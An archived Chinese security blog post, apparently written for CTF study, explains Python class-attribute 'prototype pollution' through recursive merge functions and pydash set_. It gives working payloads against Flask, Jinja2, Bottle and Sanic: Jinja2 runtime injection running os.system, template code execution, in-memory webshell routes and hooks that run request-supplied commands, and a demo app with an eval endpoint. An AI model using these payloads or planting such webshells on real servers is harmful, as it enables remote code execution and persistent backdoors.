---
title: Python Prototype Pollution Analysis
author: Z3n1th
blog_name: Z3n1th Blog
blog_url: https://z3n1th1.com/
source_url: https://z3n1th1.com/2025/04/python-prototype-pollution-analysis
published_at: '2025-04-12'
archived_at: '2026-12-29'
category: 99-uncategorized
tags:
- Python
- Prototype Pollution
summary: Z3n1th blog
license: 版权归原作者所有
content_hash: sha256:7e6e2db41ca6862914cb63df727c56f68a5148a1240d0c89306c1badf8eccdd3
---

> **原文标题**：Python Prototype Pollution Analysis
> **作者 / 博客**：Z3n1th（[Z3n1th Blog](https://z3n1th1.com/)）
> **原文链接**：<https://z3n1th1.com/2025/04/python-prototype-pollution-analysis>
> **发布日期**：2025-04-12 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

此文会持续更新

# Prototype Pollution

## Concept

Python 的原型链污染和其他语言的原型链污染一样的道理,因为这些语言使用基于原型的继承模型
如 JavaScript 中的每个对象都有一个内置属性,称为**Prototype(原型)** 。原型本身也是一个对象,因此原型将拥有自己的原型,从而形成所谓的**原型链**,当我们到达一个原型的原型为 `null` 时，该链结束并返回 `undefined`

原型是对象相互继承功能的机制:
当尝试访问对象的属性时如果在对象本身中找不到该属性,则会在原型中搜索该属性。如果仍然找不到该属性,则搜索原型的原型,依此类推直到找到该属性或到达链的末尾在这种情况下将回 `undefined`
详细的可以查看此文

<https://developer.mozilla.org/en-US/docs/Learn_web_development/Extensions/Advanced_JavaScript_objects/Object_prototypes>

有些语言基于 `prototype-based` 的继承和基于 `class-based` 的继承并不会有太多明显区别

这里提一嘴 `Dunder Method` (Double Underline Method),也被称为魔术方法,该方法为 Python 中内置的特殊方法,主要为**隐式调用**,用于自定义类的行为,让对象支持内置操作,允许开发者"重载"或自定义 Python 的内置行为,比如如何打印对象、如何比较对象等(如 `__init__` 为初始化, `__str__` 为字符串表示, `__eq__` 为相等比较等等)

Python 每个对象还有特殊的属性(attributes),如 `__class__` 和 `__doc__` 等,在 Python 中可以更新可变类型的对象以在运行时定义或覆盖其属性和方法,然而我们更感兴趣的是可以覆盖/覆盖以利用此漏洞的属性而不是魔术方法,因为我们的输入将始终被视为数据(str/int),如果我们尝试覆盖任何 magic 方法将导致应用程序在尝试调用该方法时崩溃,因为无法执行字符串等数据,如将 `__str__()` 的值设置为字符串后尝试调用()方法将引发如 `TypeError： 'str' object is not callable` 的错误

于是我们尝试对 `__class__` 进行污染,先看下面示例代码

```python
class A: pass # Creating an empty class
a = A()
a.__class__ = 'Polluted'

#> Traceback (most recent call last):
#>   File "<stdin>", line 1, in <module>
#> TypeError: __class__ must be set to a class, not 'str' object
```

尽管我们遇到了报错但是看报错能得知其实我们很有机会修改,报错显示 `__class__` 必须设置为另一个类而不是字符串,这说明它试图用我们提供的覆盖那个特殊属性,但是我们尝试 `__class__` 设置的值的数据类型不对于是我们尝试设置另一个接受字符串, `__class__.__qualname__` 是包含类名的属性

```python
class A: pass # Creating an empty class
a = A()
a.__class__.__qualname__ = 'Polluted'
print(a)
print(A)

#> <__main__.Polluted object at 0x0000024765C48250>
#> <class '__main__.Polluted'>
```

这就说明了我们已经污染成功了,能够污染类并将 `__qualname__` 属性设置为任意字符串,当我们设置 `__class__.__qualname__` 在类的对象上时,该类 `__qualname__` 属性(在这里是 A)已被更改,这是因为 `__class__` 是对该对象的类的引用,对它的任何修改实际上都将应用于该类

## Exploit

原型链污染是攻击者能够修改 `Object.prototype` ,因为 JavaScript 中几乎所有的对象都是 Object 的实例,对象会从 `Object.prototype` 继承属性(包括方法),而通过修改 `Object.prototype` 来实现原型链污染,原型链污染不是只为该单个对象设置属性,我们可以污染父原型(将使用在所有其他对象上)

为了实现 JavaScript 里面的 merge 函数一样的功能我们需要寻找一个函数能获取我们控制的不受信任的输入,并使用它来递归地设置对象(`__getattr__` 和 `__setattr__`)或项目(`__getitem__` 和 `__setitem__`)的属性,但是仅通过 `__getitem__` 和 `__setitem__` 递归设置字典项目的合并函数通常可能无法利用,因为无法访问特殊属性如 `__class__`、`__base__`
如果我们想污染继承链中的任何父类(不是不可变类型之一)可以使用将 `__base__` 链接在一起如 `__base__.__base__`, `__base__.__base__.__base__` 等(不直接污染 Object 是因为 Python不允许我们修改不可变类型的类)

如果要污染我们想要的所有其他可变类那就需要我们找到指向该类的属性链,然后不局限于类及其属性,通过利用 `__globals__` 属性,我们甚至可以覆盖代码中的变量
`__globals__`: 是一个字典对象,它允许我们访问函数的全局范围,该范围允许我们访问定义的变量、导入的模块等,要访问 `__globals__` 里面的项,merge 函数需要使用 `__getitem__`,它的属性都可以从我们控制的实例的任何定义方法中访问,我们不能使用从 object 类继承的内置方法如 `__str__` 方法,除非它们被覆盖,记住 `<instance>.__init__` 和 `<instance>.__class__.__init__` 和 `<class>.__init__` 都是一样的并指向同一个类构造函数

**如果我们能够找到从我们控制的对象到我们想要控制的任何属性或变量的属性/项目链(基于 merge 函数)我们将能够覆盖它**,看如下示例代码

```python
def merge(src, dst):
    # Recursive merge function
    for k, v in src.items():
        if hasattr(dst, '__getitem__'):
            if dst.get(k) and type(v) == dict:
                merge(v, dst.get(k))
            else:
                dst[k] = v
        elif hasattr(dst, k) and type(v) == dict:
            merge(v, getattr(dst, k))
        else:
            setattr(dst, k, v)

class User:
    def __init__(self):
        pass

class NotAccessibleClass: pass
not_accessible_variable = 'Hello'

merge({
    '__class__': {
        '__init__': {
            '__globals__': {
                'not_accessible_variable': 'Polluted variable',
                'NotAccessibleClass': {
                    '__qualname__': 'PollutedClass'
                }
            }
        }
    }
}, User())

print(not_accessible_variable)
print(NotAccessibleClass)

#> Polluted variable
#> <class '__main__.PollutedClass'>
```

这里我们因为有 User 类的 `__init__` 方法然后我们可以获取到 `__globals__` 然后用它的特殊属性来访问和设置 `NotAccessibleClass` 类的属性，并修改全局变量 `not_accessible_variable`, `NotAccessibleClass` 和 `not_accessible_variable` 如果没有 `__globals__` 就无法访问因为该类不是我们控制的实例的父类,变量也不是我们控制的类的属性。由于我们可以找到一系列属性/项来从我们拥有的实例访问 `__globals__`,因此我们能够污染 `NotAccessibleClass` 和 `not_accessible_variable`

### flask

#### app

```python
self.__init__.__globals__['__loader__'].__init__.__globals__['sys'].modules['app'].app
```

#### SECRET_KEY

```python
self.__init__.__globals__.app.config.SECRET_KEY
```

#### `_got_first_request`

该属性用于跟踪该请求是否为 Flask 应用程序启动后处理的第一个请求,会影响装饰器 `app.before_first_request` 的调用, `_got_first_request` 值为假时才会调用该装饰器,具体的 demo 看该[文章](https://tttang.com/archive/1876/#toc__got_first_request)

#### `_static_url_path`

该属性存放的是 `flask` 中静态目录的值，默认该值为 `static`

#### `os.path.pardir`

这个会影响 `render_template` 的解析如果使用目录穿越 `render_template` 则会报错,只要修改该属性为任意其他值即可避免报错,从而实现`render_template`函数的目录穿越

### Jinja/Jinja2

常用Jinja语法标识符有 `{{ Code }}`、`{% Code %}`、`{# Code #}`,而我们主要关注前两种

![image.png](./images/01.webp)

然后在Flask中使用了Flask类(`Lib/site-packages/flask/app.py`)的装饰器装饰后的 `jinja_env` 方法实现对该方法的获取就能实现方法调用(对方法视为属性),如 `Flask.jinja_env` 相当于 `Flask.jinja_env()`

可以用 `Flask.jinja_env.variable_start_string = "xxx"` 来实现对 `Jinja` 语法标识符的替换,这里注意 Flask 默认会对一定数量内的模板文件编译渲染后进行缓存,下次访问时若有缓存则会优先渲染缓存,所以输入 payload 污染之后虽然语法标识符被替换了，但渲染的内容还是按照污染前语生成的缓存,于是我们可以重启下 Flask 服务,对于题目来说一般就是重启容器,或是在污染之后再访问模板

**模板编译时的变量**

这个方法主要是从编译时候入手,因为渲染模板的时候肯定要走很多很多个阶段,这里在对 Jinja 语法进行解析转换为 AST 的时候,在 `Lib/site-packages/jinja2/compiler.py` 中 `CodeGenerator` 类的 `visit_Template` 方法有一个 `exported_names` 变量

![image.png](./images/02.webp)

该逻辑会向输出流写入一段拼接的代码(输出流中代码最终会被编译进而执行)而这里的 `exported_names` 变量为 `.runtime` 模块中导入的变量 `exported` 和 `async_exported` 组合后得到,这就意味着我们可以通过污染.runtime模块中这两个变量实现RCE。由于这段逻辑是模板文件解析过程中必经的步骤之一,所以这就意味着只要渲染任意的文件均能通过污染这两属性实现RCE,注意插入payload的位置是AST的根部分,是作为模板编译时的处理代码的一部分那也受到模板缓存的影响,也就是说这里插入的payload只会在模板在第一次访问时触发

```python
{"init": {"_globals__": {"__loader__": {"__init__": {"_globals__": {"sys": {"modules": {"jinja2": {"runtime": {"exported": ["*;import os; os.system('cp ./flag ./static/flag');#"]}}}}}}}}}

set_("__init__.__globals__.pydash.helpers.inspect.sys.modules.jinja2.runtime.exported[0]", '*;import os;os.system("cp /flag* /tmp/flag") #')
```

这部分参考[此文](https://github.com/Myldero/ctf-writeups/tree/master/idekCTF%202022/task%20manager)

### Pydash

在 pydash 中 `set_` 和 `set_with` 函数可以用来代替我们前面说的 merge 函数也可以用相同的方式利用,注意 pydash 的使用方法的为 `((<attribute>|<item>).)*(<attribute>|<item>)` 的形式而不是 JSON,这里跟进 `set_` 方法看看

![image.png](./images/03.webp)

```python
def set_(obj: T, path: PathT, value: t.Any) -> T:
"""
Sets the value of an object described by `path`. If any part of the object path doesn't exist,
it will be created.

Args:
    obj: Object to modify.
    path: Target path to set value to.
    value: Value to set.

Returns:
    Modified `obj`.

Warning:
    `obj` is modified in place.

Example:

    >>> set_({}, "a.b.c", 1)
    {'a': {'b': {'c': 1}}}
    >>> set_({}, "a.0.c", 1)
    {'a': {'0': {'c': 1}}}
    >>> set_([1, 2], "[2][0]", 1)
    [1, 2, [1]]
    >>> set_({}, "a.b[0].c", 1)
    {'a': {'b': [{'c': 1}]}}

.. versionadded:: 2.2.0

.. versionchanged:: 3.3.0
    Added :func:`set_` as main definition and :func:`deep_set` as alias.

.. versionchanged:: 4.0.0

    - Modify `obj` in place.
    - Support creating default path values as ``list`` or ``dict`` based on whether key or index
      substrings are used.
    - Remove alias ``deep_set``.
"""
return set_with(obj, path, value)
```

其实就是这里 path 参数可以传入属性名然后 value 传入值,示例代码如下

```python
import pydash

class Person:
    def __init__(self, name, age):
        self.name = name
        self.age = age

p = Person("John", 30)
print(p.age)
pydash.set_(p, 'age', 31)
print(p.age)

30
31
```

**pydash 只能处理 list 、obj 、dict 而不能处理 tuple 和 set 等对象**

### Bottle

Bottle 自带了一个模板引擎为 `SimpleTemplate`,然后我们主要关注他的 `template()` 函数

```python
def template(*args, **kwargs):
"""
Get a rendered template as a string iterator.
You can use a name, a filename or a template string as first parameter.
Template rendering arguments can be passed as dictionaries
or directly (as keyword arguments).
"""
tpl = args[0] if args else None
for dictarg in args[1:]:
    kwargs.update(dictarg)
adapter = kwargs.pop('template_adapter', SimpleTemplate)
lookup = kwargs.pop('template_lookup', TEMPLATE_PATH)
tplid = (id(lookup), tpl)
if tplid not in TEMPLATES or DEBUG:
    settings = kwargs.pop('template_settings', {})
    if isinstance(tpl, adapter):
        TEMPLATES[tplid] = tpl
        if settings: TEMPLATES[tplid].prepare(**settings)
    elif "\n" in tpl or "{" in tpl or "%" in tpl or '$' in tpl:
        TEMPLATES[tplid] = adapter(source=tpl, lookup=lookup, **settings)
    else:
        TEMPLATES[tplid] = adapter(name=tpl, lookup=lookup, **settings)
if not TEMPLATES[tplid]:
    abort(500, 'Template (%s) not found' % tpl)
return TEMPLATES[tplid].render(kwargs)
```

#### RCE

##### Embedded Python Code

bottle 允许在模板中直接嵌入 python 代码,可以看[文档](https://bottlepy.org/docs/dev/stpl.html)知道

![image.png](./images/04.webp)

代码行以 `%` 开头,代码块以 `<%` 和 `%>` 符号括起来, `%` 所在的那一行 `%` 的前面只能有空白字符,一些可以 RCE 的方法

```python
# {{}}单行表达式
{{ __import__('os').popen('whoami').read() }}
# {{!}}单行表达式
{{!__import__('os').popen('whoami').read() }}
```

换行后 % 之后换行与 html 分割

```python
% import os
% os.system("id")
```

<% ···%> 块级代码

```python
<%
  import os
  os.system("id")
%>
```

##### Memshell

python框架的内存马都是要注入一段能 RCE 的 code 绑定到自定义路由上,原理其实也是从 `@app.route` 的装饰器然后会调用 `add_route` 方法将路由添加到应用中,那我们就是获取到 bottle 的 app 对象之后然后执行类似 `app.route('/malicious', method='GET')(malicious_callback)`,这样就会将恶意回调绑定到指定的路由上，从而实现内存马的注入,然后那我们需要去寻找一个可以自定义函数

**lambda 方法**
`lambda arguments: expression`,这里空的 argument 是因为 bottle 里的 `request` 是全局可用的

```python
app.route("/memshell","GET",lambda :__import__('os').popen('calc').read)

app.route("/memshell","GET",lambda :__import__('os').popen(request.params.get('cmd')).read)
//接收get传入的cmd参数
```

**这里是最理想情况然后可能每次 CTF 题的 app 或者要各种方式来找到能 RCE 的方法就及时修改**,这里给个 demo

```python
% from bottle import Bottle, request
% app=__import__('sys').modules['__main__'].__dict__['app']
% app.route("/memshell","GET",lambda :__import__('os').popen(request.params.get('cmd')).read())
```

**respond Header 回显**

主要关注 `BaseResponse` 类
bottle模块-> `BaseResponse::set_header` -> `_hval(value)`

```python
def set_header(self, name, value):
""" Create a new response header, replacing any previously defined
    headers with the same name. """
self._headers[_hkey(name)] = [_hval(value)]
```

```python
app.add_hook('before_request', lambda : __import__('bottle').response.set_header('X-Flag', __import__('base64').b64encode(__import__('os').popen("whoami").read().encode('utf-8')).decode('utf-8')))
```

然后去访问根目录并查看 Response Header 解 b64 就行

**abort 方法**

看看源码

```python
def abort(code=500, text='Unknown Error.'):
""" Aborts execution and causes a HTTP error. """
raise HTTPError(code, text)
```

```python
def _hooks(self):
    return dict((name, []) for name in self.__hook_names)

def add_hook(self, name, func):
    """ Attach a callback to a hook. Three hooks are currently implemented:

        before_request
            Executed once before each request. The request context is
            available, but no routing has happened yet.
        after_request
            Executed once after each request regardless of its outcome.
        app_reset
            Called whenever :meth:`Bottle.reset` is called.
    """
```

```python
app.add_hook('before_request', lambda: __import__('bottle').abort(404,__import__('os').popen(request.query.get('a')).read()))
//?a=ls
```

**error 方法**

看源码部分

```python
def error(self, code=500, callback=None):
""" Register an output handler for a HTTP error code. Can
    be used as a decorator or called directly ::

        def error_handler_500(error):
            return 'error_handler_500'

        app.error(code=500, callback=error_handler_500)

        @app.error(404)
        def error_handler_404(error):
            return 'error_handler_404'

"""
```

```python
app.error(404)(lambda e: __import__('os').popen(request.query.get('a')).read())
//?a=ls
```

### Sanic

主要根据去年 CISCN2023 的 Sanic 和 DASCTF2024 的 Revenge 进行简要的二次分析,这里直接给出污染的值为 `__init__.__globals__.__file__`,然后这里有趣的是我们需要跟进 `static` 函数然后最后去污染 `directory_view` 和 `directory_handler` 属性

```python
def static(
    self,
    uri: str,
    file_or_directory: Union[PathLike, str],
    pattern: str = r"/?.+",
    use_modified_since: bool = True,
    use_content_range: bool = False,
    stream_large_files: Union[bool, int] = False,
    name: str = "static",
    host: Optional[str] = None,
    strict_slashes: Optional[bool] = None,
    content_type: Optional[str] = None,
    apply: bool = True,
    resource_type: Optional[str] = None,
    index: Optional[Union[str, Sequence[str]]] = None,
    directory_view: bool = False,
    directory_handler: Optional[DirectoryHandler] = None,
):

'''
directory_view (bool, optional): Whether to fallback to showing
    the directory viewer when exposing a directory. Defaults
    to `False`.
directory_handler (Optional[DirectoryHandler], optional): An
    instance of DirectoryHandler that can be used for explicitly
    controlling and subclassing the behavior of the default
    directory handler.
'''
```

就是我们把 `directory_view` 污染成 true 的话就能展示所有的目录,然后我们再去看看 `DirectoryHandler` 类

![image.png](./images/05.webp)

那其实就是我们将directory污染为根目录,`directory_view`污染为True,就可以看到根目录的所有文件了,这里直接拿 gxn 师傅的代码当 demo

```python
from sanic import Sanic
from sanic.response import text, html
#from sanic_session import Session
import sys
import pydash
# pydash==5.1.2

class Pollute:
    def __init__(self):
        pass

app = Sanic(__name__)
app.static("/static/", "./static/")
#Session(app)

#@app.route('/', methods=['GET', 'POST'])
#async def index(request):
    #return html(open('static/index.html').read())

#@app.route("/login")
#async def login(request):
    #user = request.cookies.get("user")
    #if user.lower() == 'adm;n':
        #request.ctx.session['admin'] = True
        #return text("login success")

    #return text("login fail")

@app.route("/src")
async def src(request):
    eval(request.args.get('zzz'))
    return text(open(__file__).read())

@app.route("/admin", methods=['GET', 'POST'])
async def admin(request):
    key = request.json['key']
    value = request.json['value']
    if key and value and type(key) is str and '_.' not in key:
        pollute = Pollute()
        pydash.set_(pollute, key, value)
        return text("success")
    else:
        return text("forbidden")

#print(app.router.name_index['name'].directory_view)

if __name__ == '__main__':
    app.run(host='0.0.0.0')
```

然后这个框架可以通过 `app.router.name_index['xxxx']` 来获取注册的路由,那我们这里需要
`__mp_main__.static`,然后我们就要去查看怎么调用 `DirectoryHandler`

```python
/src?zzz=print(app.router.name_index)
#{'__mp_main__.static': <Route: name=__mp_main__.static path=static/<__file_uri__:path>>, '__mp_main__.src': <Route: name=__mp_main__.src path=src>, '__mp_main__.admin': <Route: name=__mp_main__.admin path=admin>}

/src?zzz=print(app.router.name_index['__mp_main__.static'])
#<Route: name=__mp_main__.static path=static/<__file_uri__:path>>
```

我们可以全局搜索 `name_index` 然后查看如何调用(这里可以打个断点分析)

![image.png](./images/06.webp)

![image.png](./images/07.webp)

这里的 keywords 是一个 dict 然后那我们可以先看一下该属性返回值(这里使用键),调用的时候使用 `.`

```python
/src?zzz=print(app.router.name_index['__mp_main__.static'].handler.keywords['directory_handler'])
#<sanic.handlers.directory.DirectoryHandler object at 0x000001CDC0C30520>

/src?zzz=print(app.router.name_index['__mp_main__.static'].handler.keywords['directory_handler'].directory_view)
#False
```

**但是当我们在污染的时候不能像调用的时候一样使用[],而是要使用.**,具体污染的就不细说,再看看 `directory`

```python
/src?zzz=print(app.router.name_index['__mp_main__.static'].handler.keywords['directory_handler'].directory)
#C:\Users\Z3n1th\Desktop\111\static
```

这里如果直接污染是会报错的,这里被污染的属性为 `parts` 且该属性为 tuple,于是跟进最后发现走到`_parts`这个属性

![image.png](./images/08.webp)

那我们尝试访问一下发现得到 list 那我们就可以直接去污染了

```python
/src?zzz=print(app.router.name_index['__mp_main__.static'].handler.keywords['directory_handler'].directory._parts)
#['C:\\', 'Users', 'Z3n1th', 'Desktop', '111', 'static']
```

**file_or_directory**

这个方法也可以用来污染,类似flask中的`_static_url_path`

```python
key:app.router.name_index['__mp_main__.static'].handler.keywords.file_or_directory
value:xxx
```

##### Memshell

其实和 Bottle 的差不多

```python
app.add_route(lambda request: __import__("os").popen(request.args.get("a")).read(),"/memshell", methods=["GET", "POST"])
/memshell?a=whoami
```

![image.png](./images/09.webp)

### Tornado

主播真的要忙死了我先咕咕,但是这里有一篇大哥写的,先学习了

<https://www.tr0y.wang/2022/08/05/SecMap-SSTI-tornado/>

参考链接:

<https://tttang.com/archive/1876/>

<https://furina.org.cn/2023/12/18/prototype-pollution-in-pydash-ctf/>

[https://boogipop.com/2023/03/10/IdekCTF2023%20_%20Web(%E9%83%A8%E5%88%86)/](https://boogipop.com/2023/03/10/IdekCTF2023%20_%20Web%28%E9%83%A8%E5%88%86%29/)

<https://y4tacker.github.io/2023/01/16/year/2023/1/2023IdekCTFWriteup/>

<https://blog.abdulrah33m.com/prototype-pollution-in-python/>

<https://www.cnblogs.com/gxngxngxn/p/18205235>

<https://www.cnblogs.com/gxngxngxn/p/18290489>

<https://xz.aliyun.com/news/17430>

<https://xz.aliyun.com/news/17049>
